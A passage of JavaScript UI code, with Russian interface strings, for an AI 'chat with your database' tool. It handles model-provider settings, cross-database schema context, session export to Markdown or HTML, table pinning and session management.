    const draw = (models) => { list.innerHTML = ''; if (!models.length) { list.appendChild(el('div', 'db-prov-empty', 'Моделей не найдено — загрузите/установите модель на сервере')); return; } for (const m of models) list.appendChild(aiModelRow(m, def.models, cfg)); };
    load.onclick = async () => { const base = (urlIn.value.trim() || fallback).replace(/\/+$/, '') + '/v1'; status.textContent = 'проверка…'; const r = await lite.dbai.apiModels({ baseUrl: base }); if (r && r.models) { status.className = 'db-prov-status ok'; status.textContent = '✓ ' + r.models.length + ' моделей'; draw(r.models); } else { status.className = 'db-prov-status err'; status.textContent = (r && r.error) || 'нет связи'; draw(def.models); } };
    draw(def.models); return wrap;
  }
  let agyLiveModels = null;     // null = ещё не загружался; массив = кэш живого списка `agy models`
  let agyModelsPromise = null;
  let agyModelsErr = '';
  async function loadAgyLiveModels(force = false) {
    if (!force && Array.isArray(agyLiveModels)) return { models: agyLiveModels, error: '' };
    if (!force && agyModelsPromise) return agyModelsPromise;
    const job = (async () => {
      try {
        const r = await lite.dbai.agyModels({ force });
        if (r && Array.isArray(r.models)) {
          agyLiveModels = r.models;
          agyModelsErr = '';
          return { models: r.models, error: '' };
        }
        agyModelsErr = (r && r.error) || 'ошибка';
        return { models: null, error: agyModelsErr };
      } catch (err) {
        agyModelsErr = String((err && err.message) || err || 'ошибка');
        return { models: null, error: agyModelsErr };
      } finally {
        if (agyModelsPromise === job) agyModelsPromise = null;
      }
    })();
    if (!force) agyModelsPromise = job;
    return job;
  }
  function populateAgyModelSelect(sel, d, pc) {
    const curModel = parseAgentId(d.agent).model || '';
    sel.innerHTML = '';
    const addM = (val, label, parent, disabled = false) => {
      const o = document.createElement('option');
      o.value = val;
      o.textContent = label;
      if (disabled) o.disabled = true;
      (parent || sel).appendChild(o);
      return o;
    };
    addM('', t('По умолчанию (agy)'));
    const pinned = (pc && pc.antigravity && Array.isArray(pc.antigravity.models)) ? pc.antigravity.models : [];
    const live = Array.isArray(agyLiveModels) ? agyLiveModels : [];
    const pinnedSet = new Set(pinned.map((m) => m.id));
    const others = live.filter((m) => !pinnedSet.has(m.id));
    if (pinned.length && others.length) {
      const gPin = document.createElement('optgroup');
      gPin.label = t('Избранные');
      for (const m of pinned) addM(m.id, m.name || m.id, gPin);
      sel.appendChild(gPin);
      const gAll = document.createElement('optgroup');
      gAll.label = t('Все модели');
      for (const m of others) addM(m.id, m.name || m.id, gAll);
      sel.appendChild(gAll);
    } else {
      const list = pinned.length ? pinned : live;
      for (const m of list) addM(m.id, m.name || m.id);
    }
    if (curModel && !pinnedSet.has(curModel) && !live.some((m) => m.id === curModel)) {
      addM(curModel, curModel);
    }
    if (!pinned.length && !live.length) {
      if (agyModelsPromise) addM('__loading__', t('Загрузка моделей…'), null, true);
      else if (agyModelsErr) addM('__err__', '⚠ ' + agyModelsErr, null, true);
    }
    const gRef = document.createElement('optgroup');
    gRef.label = '—';
    addM('__refresh__', t('↻ Обновить модели'), gRef);
    sel.appendChild(gRef);
    sel.value = curModel;
    sel.title = curModel ? t('Модель Antigravity: {0}', curModel) : t('Модель Antigravity');
  }
  function aiAgyPanel(cfg) {
    const wrap = el('div', 'db-prov-panel');
    wrap.appendChild(el('div', 'db-prov-hint', 'Используется локально установленный Antigravity CLI (agy) по вашей подписке — API-ключ не требуется. Авторизация выполняется командой «agy» в терминале.'));
    const bar = el('div', 'db-prov-bar');
    const load = el('button', 'btn', 'Загрузить модели');
    const search = el('input', 'db-prov-search'); search.placeholder = 'Фильтр моделей…';
    const status = el('span', 'db-prov-status');
    bar.append(load, search, status); wrap.appendChild(bar);
    const list = el('div', 'db-prov-list'); wrap.appendChild(list);
    let all = Array.isArray(agyLiveModels) && agyLiveModels.length ? agyLiveModels.slice() : cfg.antigravity.models.slice();
    const draw = () => {
      const q = search.value.trim().toLowerCase();
      list.innerHTML = '';
      const shown = q ? all.filter((m) => (m.id + ' ' + (m.name || '')).toLowerCase().includes(q)) : all;
      if (!shown.length) { list.appendChild(el('div', 'db-prov-empty', 'Нажмите «Загрузить модели»')); return; }
      for (const m of shown) list.appendChild(aiModelRow(m, cfg.antigravity.models, cfg, m.id));
    };
    search.oninput = draw;
    const runLoad = async (force) => {
      load.disabled = true;
      status.className = 'db-prov-status';
      status.textContent = 'загрузка…';
      try {
        const r = await loadAgyLiveModels(force);
        if (!wrap.isConnected) return;
        if (r && r.models) {
          all = r.models;
          status.className = 'db-prov-status ok';
          status.textContent = all.length + ' моделей';
          draw();
        } else {
          status.className = 'db-prov-status err';
          status.textContent = (r && r.error) || 'ошибка';
        }
      } finally {
        if (wrap.isConnected) load.disabled = false;
      }
    };
    load.onclick = () => runLoad(true);
    draw();
    if (agyLiveModels === null) runLoad(false);
    return wrap;
  }
  function openProvidersModal(host, initialTab) {
    const cfg = aiProviders();
    const { m, close } = makeModal('<h2>Модели и провайдеры</h2>', () => renderAiChat(host));
    m.classList.add('db-modal', 'db-prov-modal');
    m.appendChild(el('div', 'db-prov-sub', 'Глобальные настройки — общие для всех баз. Отмеченные модели появятся в выпадашке выбора агента (OpenRouter с «OR», Antigravity — в избранных).'));
    const tabsEl = el('div', 'db-prov-tabs'); const bodyEl = el('div', 'db-prov-bodywrap');
    const panels = {
      openrouter: () => aiOrPanel(cfg),
      ollama: () => aiLocalPanel('ollama', cfg),
      lmstudio: () => aiLocalPanel('lmstudio', cfg),
      antigravity: () => aiAgyPanel(cfg),
    };
    const curKind = parseAgentId(aiData().agent).kind;
    let active = (initialTab && panels[initialTab]) ? initialTab : (curKind === 'agy' ? 'antigravity' : 'openrouter');
    const paint = () => { bodyEl.innerHTML = ''; bodyEl.appendChild(panels[active]()); [...tabsEl.children].forEach((b) => b.classList.toggle('on', b.dataset.k === active)); };
    for (const [k, lbl] of [['openrouter', 'OpenRouter'], ['ollama', 'Ollama'], ['lmstudio', 'LM Studio'], ['antigravity', 'Antigravity']]) { const b = el('button', 'db-prov-tab', lbl); b.dataset.k = k; b.onclick = () => { active = k; paint(); }; tabsEl.appendChild(b); }
    m.append(tabsEl, bodyEl);
    const acts = el('div', 'gm-actions'); acts.style.marginTop = '12px'; const done = el('button', 'btn primary', 'Готово'); done.onclick = () => close(); acts.appendChild(done); m.appendChild(acts);
    paint();
  }
  // ── кросс-БД: чат привязан к подключению, но сравнить две базы иначе невозможно. Схемы
  // дополнительных подключений идут в промпт кратко (имена таблиц и колонок), а выполняется
  // запрос на той базе, которую выбрали в карточке.
  const aiExtraSchemaCache = new Map();   // connId → компактный текст схемы
  const AI_EXTRA_BUDGET = 4000;
  function aiExtraConns(st) { return (st.extraConns || []).filter((id) => id !== dbActiveId && dbConnsList.some((c) => c.id === id)); }
  function aiConnName(id) { const c = dbConnsList.find((x) => x.id === id); return (c && c.name) || id; }
  async function aiLoadExtraSchemas(st) {
    for (const id of aiExtraConns(st)) {
      if (aiExtraSchemaCache.has(id)) continue;
      const r = await lite.db.columns(id);
      if (!r || r.error) { toast(`База «${aiConnName(id)}»: схема не прочитана` + (r && r.error ? ` (${r.error})` : ''), { kind: 'err' }); aiExtraSchemaCache.set(id, ''); continue; }
      const cols = r.columns || {};
      const lines = [];
      let used = 0;
      for (const key of Object.keys(cols).sort()) {
        const line = `- ${key}: ${(cols[key] || []).join(', ')}`;
        if (used + line.length > AI_EXTRA_BUDGET) { lines.push(`- … ещё ${Object.keys(cols).length - lines.length} таблиц`); break; }
        lines.push(line); used += line.length;
      }
      aiExtraSchemaCache.set(id, lines.join('\n'));
    }
  }
  function aiExtraSchemaDoc(st) {
    const ids = aiExtraConns(st);
    if (!ids.length) return '';
    const parts = ['', '=== ДРУГИЕ ПОДКЛЮЧЁННЫЕ БАЗЫ ===',
      'Запрос к такой базе начинай первой строкой «-- @db <имя базы>» — приложение выполнит его на ней. Межбазовых JOIN не бывает: для сравнения дай ОТДЕЛЬНЫЙ запрос на каждую базу.'];
    for (const id of ids) parts.push(`\n## база «${aiConnName(id)}»`, aiExtraSchemaCache.get(id) || '(схема не прочитана)');
    return parts.join('\n');
  }
  function openExtraConnsModal(host) {
    const st = aiSession();
    const others = dbConnsList.filter((c) => c.id !== dbActiveId);
    const { m, close } = makeModal('<h2>Другие базы в контексте</h2>'); m.classList.add('db-modal', 'db-prov-modal');
    m.appendChild(el('div', 'db-prov-sub', 'Схемы отмеченных баз агент увидит дополнительно и сможет предложить запрос к любой из них — выполнится он на выбранной базе.'));
    if (!others.length) { m.appendChild(el('div', 'db-prov-empty', 'Других подключений пока нет')); return; }
    const sel = new Set(st.extraConns || []);
    const list = el('div', 'db-prov-list');
    for (const c of others) {
      const row = el('div', 'db-prov-mrow');
      const cb = el('input'); cb.type = 'checkbox'; cb.checked = sel.has(c.id);
      cb.onchange = () => { if (cb.checked) sel.add(c.id); else sel.delete(c.id); };
      const lab = el('label', 'db-prov-mcheck'); lab.appendChild(cb);
      const info = el('div', 'db-prov-minfo');
      info.append(el('div', 'db-prov-mname', c.name), el('div', 'db-prov-mmeta', `${DB_TYPES[c.type] || c.type}${c.database ? ' · ' + c.database : ''}`));
      row.append(lab, info); list.appendChild(row);
    }
    m.appendChild(list);
    const acts = el('div', 'gm-actions'); acts.style.marginTop = '12px';
    const save = el('button', 'btn primary', 'Сохранить');
    save.onclick = () => { st.extraConns = [...sel]; aiPersist(); close(); renderAiChat(host); };
    acts.appendChild(save); m.appendChild(acts);
  }
  // ── экспорт сессии: разбор с базой — это готовый отчёт, но вынести его наружу было нечем
  function aiMdTable(cols, rows, max = 50) {
    const esc = (v) => { const s = fmtVal(v); return String(s == null ? 'NULL' : s).replace(/\|/g, '\\|').replace(/\s*\n\s*/g, ' '); };
    const out = ['| ' + cols.join(' | ') + ' |', '| ' + cols.map(() => '---').join(' | ') + ' |'];
    for (const r of rows.slice(0, max)) out.push('| ' + cols.map((_, i) => esc(r[i])).join(' | ') + ' |');
    if (rows.length > max) out.push('', `_… ещё ${rows.length - max} строк_`);
    return out;
  }
  function aiExportMarkdown(st) {
    const conn = (dbActiveConn && dbActiveConn.name) || 'база';
    const lines = [`# ${aiSessTitle(st)}`, '', `База: ${conn} · дата: ${new Date(st.ts || Date.now()).toLocaleString('ru-RU')}`, ''];
    if (st.systemNote) lines.push('> Инструкция сессии: ' + st.systemNote, '');
    for (const m of st.messages) {
      if (m.role === 'user') lines.push('## Вопрос', '', m.text || '', '');
      else if (m.role === 'assistant') { if (!m.streaming && (m.text || '').trim()) lines.push('## Ответ', '', m.text, ''); }
      else if (m.role === 'result') {
        lines.push('### Запрос' + (m.connName ? ` — база «${m.connName}»` : ''), '', '```sql', m.sql || '', '```', '');
        if (m.note) lines.push('_Инструкция к отчёту: ' + m.note + '_', '');
        if (m.error) lines.push('**Ошибка:** ' + m.error, '');
        else if (m.columns) {
          lines.push(`**Результат — строк: ${(m.rows || []).length}**`, '');
          if (m.chart) lines.push(`{{chart:${m._mid || ''}}}`, '');
          lines.push(...aiMdTable(m.columns, m.rows || []), '');
        }
      }
    }
    if (st.usage && (st.usage.in || st.usage.out)) lines.push('---', '', `Расход агента: ${aiUsageText(st.usage)}`);
    return lines.join('\n');
  }
  // графики живут только в DOM (Chart.js рисует в canvas) — в HTML-отчёт кладём их снимки
  function aiChartPngs(host) {
    const map = new Map();
    host.querySelectorAll('.db-ai-log > [data-mid] canvas').forEach((cv) => {
      const holder = cv.closest('[data-mid]');
      if (!holder || map.has(holder.dataset.mid)) return;
      try { map.set(holder.dataset.mid, cv.toDataURL('image/png')); } catch (_) { /* пустой/грязный canvas — просто без картинки */ }
    });
    return map;
  }
  function aiExportSession(host) {
    const st = aiSession();
    if (!st.messages.length) { toast('Сессия пуста — экспортировать нечего'); return; }
    const md = aiExportMarkdown(st);
    const base = (aiSessTitle(st) || 'chat').replace(/[^\wа-яА-ЯёЁ -]+/g, '').trim().slice(0, 40) || 'chat';
    const saveMd = async () => {
      const r = await lite.db.saveText(base + '.md', md.replace(/^\{\{chart:[^}]*\}\}\n?/gm, ''));
      if (r && r.error) toast(r.error, { kind: 'err' }); else if (!r || !r.canceled) toast('Отчёт сохранён');
    };
    const saveHtml = async () => {
      const pngs = aiChartPngs(host);
      const withCharts = md.replace(/\{\{chart:([^}]*)\}\}/g, (_m, mid) => (pngs.get(mid) ? `<img src="${pngs.get(mid)}" alt="график">` : ''));
      // тот же фильтр, что в чате: отчёт откроют в браузере, а текст агента мог нести разметку со скриптом
      let body; try { body = sanitizeMdHtml(marked.parse(withCharts, { gfm: true, breaks: true })); } catch (_) { body = null; }
      if (body == null) { toast('Не удалось собрать HTML-отчёт', { kind: 'err' }); return; }
      const html = `<!doctype html><html lang="ru"><head><meta charset="utf-8"><title>${xmlEsc(aiSessTitle(st))}</title>
<style>body{font:14px/1.55 -apple-system,Segoe UI,Roboto,sans-serif;max-width:60rem;margin:2rem auto;padding:0 1rem;color:#1a1d21}
h1{font-size:1.6rem}h2{font-size:1.2rem;margin-top:2rem}h3{font-size:1rem;color:#555}
table{border-collapse:collapse;margin:.6rem 0;font-size:.85rem;display:block;overflow-x:auto}
th,td{border:1px solid #d7dbe0;padding:.25rem .5rem;text-align:left}th{background:#f3f5f7}
pre{background:#f6f8fa;border:1px solid #e3e7ea;border-radius:.4rem;padding:.6rem .8rem;overflow-x:auto}
code{font-family:ui-monospace,Menlo,Consolas,monospace;font-size:.85em}img{max-width:100%}
blockquote{border-left:3px solid #c9ced4;margin:0;padding:.2rem 0 .2rem .8rem;color:#555}</style></head><body>${body}</body></html>`;
      const r = await lite.db.saveText(base + '.html', html);
      if (r && r.error) toast(r.error, { kind: 'err' }); else if (!r || !r.canceled) toast('Отчёт сохранён');
    };
    showConfirm('Экспорт сессии', 'В каком формате сохранить отчёт? HTML сохраняет графики картинками, Markdown — только текст и таблицы.',
      'HTML', saveHtml, 'Markdown', saveMd);
  }
  // какие таблицы всегда идут агенту с полной структурой (остальные — списком имён)
  function openPinTablesModal(host) {
    const st = aiSession();
    const keys = Object.keys(dbColsCache || {}).sort();
    const { m, close } = makeModal('<h2>Таблицы в контексте агента</h2>'); m.classList.add('db-modal', 'db-prov-modal');
    m.appendChild(el('div', 'db-prov-sub', 'Отмеченные таблицы всегда уходят агенту с полной структурой. Остальные он видит списком имён и может запросить отдельно.'));
    if (!keys.length) { m.appendChild(el('div', 'db-prov-empty', 'Схема ещё читается — попробуйте позже')); return; }
    const sel = new Set(st.pinTables || []);
    const bar = el('div', 'db-prov-bar');
    const search = el('input', 'db-prov-search'); search.placeholder = 'Фильтр таблиц…';
    const status = el('span', 'db-prov-status');
    bar.append(search, status); m.appendChild(bar);
    const list = el('div', 'db-prov-list'); m.appendChild(list);
    const draw = () => {
      const q = search.value.trim().toLowerCase();
      list.innerHTML = '';
      status.textContent = sel.size ? sel.size + ' выбрано' : 'ничего не выбрано';
      const shown = (q ? keys.filter((k) => k.toLowerCase().includes(q)) : keys).slice(0, 500);
      if (!shown.length) { list.appendChild(el('div', 'db-prov-empty', 'Ничего не найдено')); return; }
      for (const k of shown) {
        const row = el('div', 'db-prov-mrow');
        const cb = el('input'); cb.type = 'checkbox'; cb.checked = sel.has(k);
        cb.onchange = () => { if (cb.checked) sel.add(k); else sel.delete(k); status.textContent = sel.size ? sel.size + ' выбрано' : 'ничего не выбрано'; };
        const lab = el('label', 'db-prov-mcheck'); lab.appendChild(cb);
        const info = el('div', 'db-prov-minfo');
        info.append(el('div', 'db-prov-mname', k), el('div', 'db-prov-mmeta', ((dbColsCache || {})[k] || []).length + ' колонок'));
        row.append(lab, info); list.appendChild(row);
      }
    };
    search.oninput = draw; draw();
    const acts = el('div', 'gm-actions'); acts.style.marginTop = '12px';
    const clear = el('button', 'btn', 'Снять все'); clear.onclick = () => { sel.clear(); draw(); };
    const save = el('button', 'btn primary', 'Сохранить');
    save.onclick = async () => { const picked = [...sel]; close(); st.pinTables = picked; aiPersist(); renderAiChat(host); await aiPinTables(picked); };
    acts.append(clear, save); m.appendChild(acts);
  }
  // инструкция сессии: правила ответа/глоссарий, которые уезжают агенту с каждым вопросом
  function openSessionNoteModal(host) {
    const st = aiSession();
    const { m, close } = makeModal('<h2>Инструкция сессии</h2>'); m.classList.add('db-modal');
    m.appendChild(el('div', 'db-prov-sub', 'Действует только в этой сессии и уезжает агенту с каждым вопросом: правила ответа, бизнес-глоссарий, особенности данных.'));
    const ta = el('textarea', 'db-ai-notearea'); ta.rows = 8; ta.value = st.systemNote || '';
    ta.placeholder = 'Напр.: выручка = amount × qty; даты считать по МСК; отвечать таблицей, без вступлений.';
    m.appendChild(ta);
    const acts = el('div', 'gm-actions'); acts.style.marginTop = '12px';
    const clear = el('button', 'btn', 'Очистить'); clear.onclick = () => { ta.value = ''; ta.focus(); };
    const save = el('button', 'btn primary', 'Сохранить');
    save.onclick = () => { st.systemNote = ta.value.trim(); aiPersist(); close(); renderAiChat(host); };
    acts.append(clear, save); m.appendChild(acts);
    setTimeout(() => ta.focus(), 30);
  }
  const RU_MONTHS = ['января', 'февраля', 'марта', 'апреля', 'мая', 'июня', 'июля', 'августа', 'сентября', 'октября', 'ноября', 'декабря'];
  function aiDayKey(ts) { const dt = new Date(ts || 0); return dt.getFullYear() + '-' + dt.getMonth() + '-' + dt.getDate(); }
  function aiDateLabel(ts) { const dt = new Date(ts || 0); return `${dt.getDate()} ${RU_MONTHS[dt.getMonth()]} ${dt.getFullYear()}`; }
  function aiSessionRow(s, d, host) {
    const row = el('div', 'db-ai-sess' + (s.id === d.activeId ? ' on' : ''));
    if (s.pinned) row.appendChild(icon('pin', 12));
    row.appendChild(el('div', 'db-ai-sess-t', aiSessTitle(s)));
    const acts = el('div', 'db-ai-sess-acts');
    const pin = iconBtn('db-ai-sess-act' + (s.pinned ? ' on' : ''), 'pin', s.pinned ? 'Открепить' : 'Закрепить', 13); pin.onclick = (e) => { e.stopPropagation(); s.pinned = !s.pinned; aiPersist(); renderAiChat(host); };
    const ren = iconBtn('db-ai-sess-act', 'pencil', 'Переименовать', 13); ren.onclick = (e) => { e.stopPropagation(); showPrompt('Переименовать сессию', 'Название:', aiSessTitle(s), (v) => { s.title = String(v).trim(); aiPersist(); renderAiChat(host); }); };
    const del = iconBtn('db-ai-sess-act danger', 'trash', 'Удалить сессию', 13); del.onclick = (e) => { e.stopPropagation(); showConfirm('Удалить сессию?', `Сессия «${aiSessTitle(s)}» будет удалена безвозвратно.`, 'Удалить', () => aiDeleteSession(host, s.id)); };
    acts.append(pin, ren, del); row.appendChild(acts);
    row.onclick = () => { if (s.id !== d.activeId) aiSwitchSession(host, s.id); };
    return row;
  }
  // поиск по сессиям: название + текст реплик (результаты запросов не ищем — там данные, не разговор)
  function aiSessMatch(s, q) {
    if (!q) return true;
    if (aiSessTitle(s).toLowerCase().includes(q)) return true;
    return (s.messages || []).some((m) => (m.role === 'user' || m.role === 'assistant') && String(m.text || '').toLowerCase().includes(q));
  }
  function renderSessionList(list, d, host) {
    list.innerHTML = '';
    const q = aiSessQuery.trim().toLowerCase();
    const found = d.sessions.filter((s) => aiSessMatch(s, q));
    if (!found.length) { list.appendChild(el('div', 'db-prov-empty', 'Ничего не найдено')); return; }
    const pinned = found.filter((s) => s.pinned).sort((a, b) => (b.ts || 0) - (a.ts || 0));
    const others = found.filter((s) => !s.pinned).sort((a, b) => (b.ts || 0) - (a.ts || 0));
    if (pinned.length) { list.appendChild(el('div', 'db-ai-sess-group', 'Закреплённые')); for (const s of pinned) list.appendChild(aiSessionRow(s, d, host)); }
    let lastKey = null;
    for (const s of others) { const k = aiDayKey(s.ts); if (k !== lastKey) { list.appendChild(el('div', 'db-ai-sess-group', aiDateLabel(s.ts))); lastKey = k; } list.appendChild(aiSessionRow(s, d, host)); }
  }
  function renderAiChat(host) {
    // транскрипт читается с диска один раз на подключение — до этого рисовать нечего
    if (!aiLoaded.has(dbActiveId)) {
      const connId = dbActiveId;
      destroyChartsIn(host);
      host.innerHTML = '';
      host.appendChild(el('div', 'git-loading', 'Загрузка истории чатов…'));
      aiLoadSessions(connId)
        .then(() => { if (dbActiveId === connId && wsView === 'ai') renderAiChat(host); })
        .catch((e) => toast('Не удалось открыть историю чатов: ' + (e && e.message ? e.message : e), { kind: 'err' }));
      return;
    }
    const d = aiData(); const st = aiSession(); st._streamEl = null;
    destroyChartsIn(host);
    host.innerHTML = '';
    // ── left: sessions column (collapsible, state remembered) ──
    const collapsed = !!dbUi.aiSessCollapsed;
    const toggleSess = () => { dbUi.aiSessCollapsed = !dbUi.aiSessCollapsed; saveDbUi(); renderAiChat(host); };
    const col = el('div', 'db-ai-sessions-col' + (collapsed ? ' collapsed' : ''));
    if (collapsed) {
      const exp = iconBtn('drow-act', 'chevron-right', 'Развернуть панель сессий', 16); exp.onclick = toggleSess;
      const nb = iconBtn('drow-act', 'plus', 'Новая сессия', 16); nb.onclick = () => aiNewSession(host);
      col.append(exp, nb);
    } else {
      const colHead = el('div', 'db-ai-sessions-head');
      const collapseBtn = iconBtn('drow-act', 'chevron-left', 'Свернуть панель', 15); collapseBtn.onclick = toggleSess;
      colHead.append(collapseBtn, el('span', 'db-ai-sessions-title', 'Сессии'));
      const newBtn = el('button', 'db-ai-sessnew'); newBtn.append(icon('plus', 13), el('span', null, 'Новый')); newBtn.title = 'Новая сессия'; newBtn.onclick = () => aiNewSession(host);
      colHead.appendChild(newBtn);
      const slist = el('div', 'db-ai-sessions-list'); renderSessionList(slist, d, host);
      const sbox = el('div', 'db-ai-sess-searchbox');
      const sIn = el('input', 'db-ai-sess-search'); sIn.placeholder = 'Поиск по сессиям…'; sIn.value = aiSessQuery;
      // перерисовываем только список — иначе полный ре-рендер чата отбирает фокус на каждой букве
      sIn.oninput = () => { aiSessQuery = sIn.value; renderSessionList(slist, d, host); };
      sbox.appendChild(sIn);
      col.append(colHead, sbox, slist);
    }
    // ── right: chat column ──
    const chat = el('div', 'db-ai-chat-col');
    const head = el('div', 'db-ai-head');
    head.append(icon('sparkles', 15), el('span', 'db-ai-title', 'Чат с базой'), el('span', 'db-ro-badge', 'read-only'));
    if (dbActiveConn && dbActiveConn.noCloud) {
      const b = el('span', 'db-ai-privacy-badge', aiDataWithheld() ? 'данные не отправляются' : 'локальная модель');
      b.title = aiDataWithheld()
        ? 'Подключение помечено «не отправлять данные во внешние модели»: агент получает только структуру, без строк и примеров значений.'
        : 'Выбрана локальная модель — данные не покидают эту машину.';
      head.appendChild(b);
    }
    const sp = el('span'); sp.style.flex = '1'; head.appendChild(sp);
    const autoBtn = el('button', 'db-ai-toggle' + (aiAutoReport() ? ' on' : ''));
    autoBtn.append(icon('sparkles', 13), el('span', null, 'Авто-вывод'));
    autoBtn.title = 'Включено: после выполнения запроса агент сам пишет вывод. Выключено: результат просто показывается, вывод — по кнопке.';
    autoBtn.onclick = () => { dbUi.aiAutoReport = !aiAutoReport(); saveDbUi(); renderAiChat(host); };
    const noteBtn = el('button', 'db-ai-toggle' + (st.systemNote ? ' on' : ''));
    noteBtn.append(icon('note', 13), el('span', null, 'Инструкция'));
    noteBtn.title = st.systemNote ? 'Инструкция сессии задана — нажмите, чтобы изменить' : 'Задать инструкцию для этой сессии (правила ответа, глоссарий)';
    noteBtn.onclick = () => openSessionNoteModal(host);
    const extraCount = aiExtraConns(st).length;
    const extraBtn = el('button', 'db-ai-toggle' + (extraCount ? ' on' : ''));
    extraBtn.append(icon('layers', 13), el('span', null, 'Ещё базы' + (extraCount ? ' · ' + extraCount : '')));
    extraBtn.title = 'Добавить схемы других подключений в контекст агента (кросс-БД сравнение)';
    extraBtn.onclick = () => openExtraConnsModal(host);
    const expBtn = iconBtn('drow-act', 'download', 'Экспорт сессии в отчёт', 15);
    expBtn.onclick = () => aiExportSession(host);
    if (st.usage && (st.usage.in || st.usage.out)) {
      const badge = el('span', 'db-ai-usage', aiUsageText(st.usage));
      badge.title = `Отправлено токенов: ${st.usage.in} · получено: ${st.usage.out}` + (st.usage.cost ? ` · оценка стоимости: $${st.usage.cost.toFixed(4)}` : '');
      head.appendChild(badge);
    }
    const pinCount = (st.pinTables || []).length;
    const tblBtn = el('button', 'db-ai-toggle' + (pinCount ? ' on' : ''));
    tblBtn.append(icon('database', 13), el('span', null, 'Таблицы' + (pinCount ? ' · ' + pinCount : '')));
    tblBtn.title = 'Какие таблицы всегда показывать агенту с полной структурой';
    tblBtn.onclick = () => openPinTablesModal(host);
    head.append(autoBtn, tblBtn, extraBtn, noteBtn, expBtn);
    const agentSel = el('select', 'db-ai-agent'); agentSel.title = 'Агент / модель';
    const curAg = parseAgentId(d.agent);
    const isAgySelected = curAg.kind === 'agy';
    const addOpt = (val, label, parent, selMatch) => {
      const o = document.createElement('option');
      o.value = val;
      o.textContent = label;
      if (selMatch !== undefined ? selMatch : val === d.agent) o.selected = true;
      (parent || agentSel).appendChild(o);
    };
    addOpt('claude', 'Claude'); addOpt('codex', 'Codex'); addOpt('agy', 'Antigravity', null, isAgySelected);
    const pc = aiProviders();
    const grp = (label, models, prefix, kind) => { if (!models.length) return; const g = document.createElement('optgroup'); g.label = label; for (const mm of models) addOpt(kind + '::' + mm.id, prefix + ' ' + (mm.name || mm.id), g); agentSel.appendChild(g); };
    grp('OpenRouter', pc.openrouter.models, 'OR', 'or');
    grp('Ollama', pc.ollama.models, 'Ollama', 'ollama');
    grp('LM Studio', pc.lmstudio.models, 'LMStudio', 'lmstudio');
    const og = document.createElement('optgroup'); og.label = '—'; addOpt('__settings__', '⚙ Настроить модели…', og); agentSel.appendChild(og);
    if (!isAgySelected && agentSel.value && agentSel.value !== '__settings__' && agentSel.value !== d.agent) d.agent = agentSel.value;
    agentSel.onchange = () => {
      if (agentSel.value === '__settings__') {
        agentSel.value = isAgySelected ? 'agy' : d.agent;
        openProvidersModal(host, isAgySelected ? 'antigravity' : undefined);
        return;
      }
      if (agentSel.value === 'agy') {
        const savedModel = typeof dbUi.aiAgyModel === 'string' ? dbUi.aiAgyModel : '';
        d.agent = savedModel ? ('agy::' + savedModel) : 'agy';
      } else {
        d.agent = agentSel.value;
      }
      dbUi.aiAgent = d.agent; saveDbUi();
      if (dbActiveConn && dbActiveConn.noCloud && agentIsCloud(d.agent)) toast('Внешняя модель: агент получит только структуру базы, без строк данных');
      renderAiChat(host);
    };
    head.append(agentSel);
    if (isAgySelected) {
      const agyModelSel = el('select', 'db-ai-agent db-ai-agymodel');
      populateAgyModelSelect(agyModelSel, d, pc);
      agyModelSel.onchange = async () => {
        if (agyModelSel.value === '__refresh__') {
          agyModelSel.value = parseAgentId(d.agent).model || '';
          agyModelSel.disabled = true;
          const r = await loadAgyLiveModels(true);
          if (!agyModelSel.isConnected) return;
          agyModelSel.disabled = false;
          populateAgyModelSelect(agyModelSel, d, aiProviders());
          if (r && r.error) toast(r.error, { kind: 'err' });
          return;
        }
        const m = agyModelSel.value;
        d.agent = m ? ('agy::' + m) : 'agy';
        dbUi.aiAgent = d.agent;
        dbUi.aiAgyModel = m || '';
        saveDbUi();
        agyModelSel.title = m ? t('Модель Antigravity: {0}', m) : t('Модель Antigravity');
      };
      head.append(agyModelSel);
      if (agyLiveModels === null) {
        loadAgyLiveModels(false).then(() => {
          if (agyModelSel.isConnected) populateAgyModelSelect(agyModelSel, d, aiProviders());
        });
      }
    }
    const log = el('div', 'db-ai-log');
    if (!st.messages.length) {
      const w = el('div', 'db-ai-welcome');
      w.append(el('div', 'db-ai-welcome-h', 'Спросите базу на обычном языке'), el('div', 'db-ai-welcome-s', 'Агент знает структуру всех таблиц, сам сформирует SELECT, покажет его и выполнит после вашего подтверждения. Только чтение — ничего не меняется.'));
      const chips = el('div', 'db-ai-chips');
      for (const s of AI_SUGGEST) { const c = el('button', 'db-ai-chip', s); c.onclick = () => { ta.value = s; ta.focus(); }; chips.appendChild(c); }
      w.appendChild(chips); log.appendChild(w);
    }
    log.classList.toggle('busy', !!st._busy);
    for (const msg of st.messages) log.appendChild(aiMakeNode(msg, host));
    const inputBar = el('div', 'db-ai-inputbar');
    const ta = el('textarea', 'db-ai-input'); ta.placeholder = 'Спросите о данных… (Enter — отправить, Shift+Enter — перенос)'; ta.rows = 2; ta.disabled = !!st._busy;
    const send = el('button', 'btn primary db-ai-send'); send.textContent = st._busy ? 'Стоп' : (st._editing ? 'Переспросить' : 'Спросить');
    send.onclick = () => { if (st._busy) { aiAbortSession(st); return; } const v = ta.value.trim(); if (v) { ta.value = ''; aiSend(host, v); } };
    ta.onkeydown = (e) => { if (e.key === 'Enter' && !e.shiftKey) { e.preventDefault(); send.onclick(); } };
    inputBar.append(ta, send);
    chat.append(head, log);
    if (st._editing) {
      const eb = el('div', 'db-ai-editbar');
      eb.append(icon('pencil', 12), el('span', 'db-ai-editbar-t', 'Правка сообщения — всё, что было после него, будет пересоздано'));
      const cancelEd = el('button', 'btn', 'Отмена'); cancelEd.onclick = () => { st._editing = null; renderAiChat(host); };
      eb.appendChild(cancelEd); chat.appendChild(eb);
      ta.value = st._editing.text;
      setTimeout(() => { ta.focus(); ta.setSelectionRange(ta.value.length, ta.value.length); }, 0);
    }
    chat.appendChild(inputBar);
    host.append(col, chat);
    log.scrollTop = log.scrollHeight;
  }
  // ── инкрементальный рендер: полная перерисовка на каждое событие убивала графики и гриды
  // прошлых сообщений и заметно тормозила на длинной сессии. Точечно добавляем/заменяем ОДИН узел,
  // а состояние «идёт запрос» переключаем классом, а не пересборкой DOM.
  function aiLogEl(host) { return host.querySelector('.db-ai-log'); }
  function aiMsgNode(host, msg) { return msg._mid ? host.querySelector(`.db-ai-log > [data-mid="${msg._mid}"]`) : null; }
  function aiMakeNode(msg, host) {
    if (!msg._mid) msg._mid = 'm' + (++aiSeq);
    const node = renderAiMsg(msg, host);
    node.dataset.mid = msg._mid;
    return node;
  }
  function aiSyncBusy(host) {
    const st = aiSession();
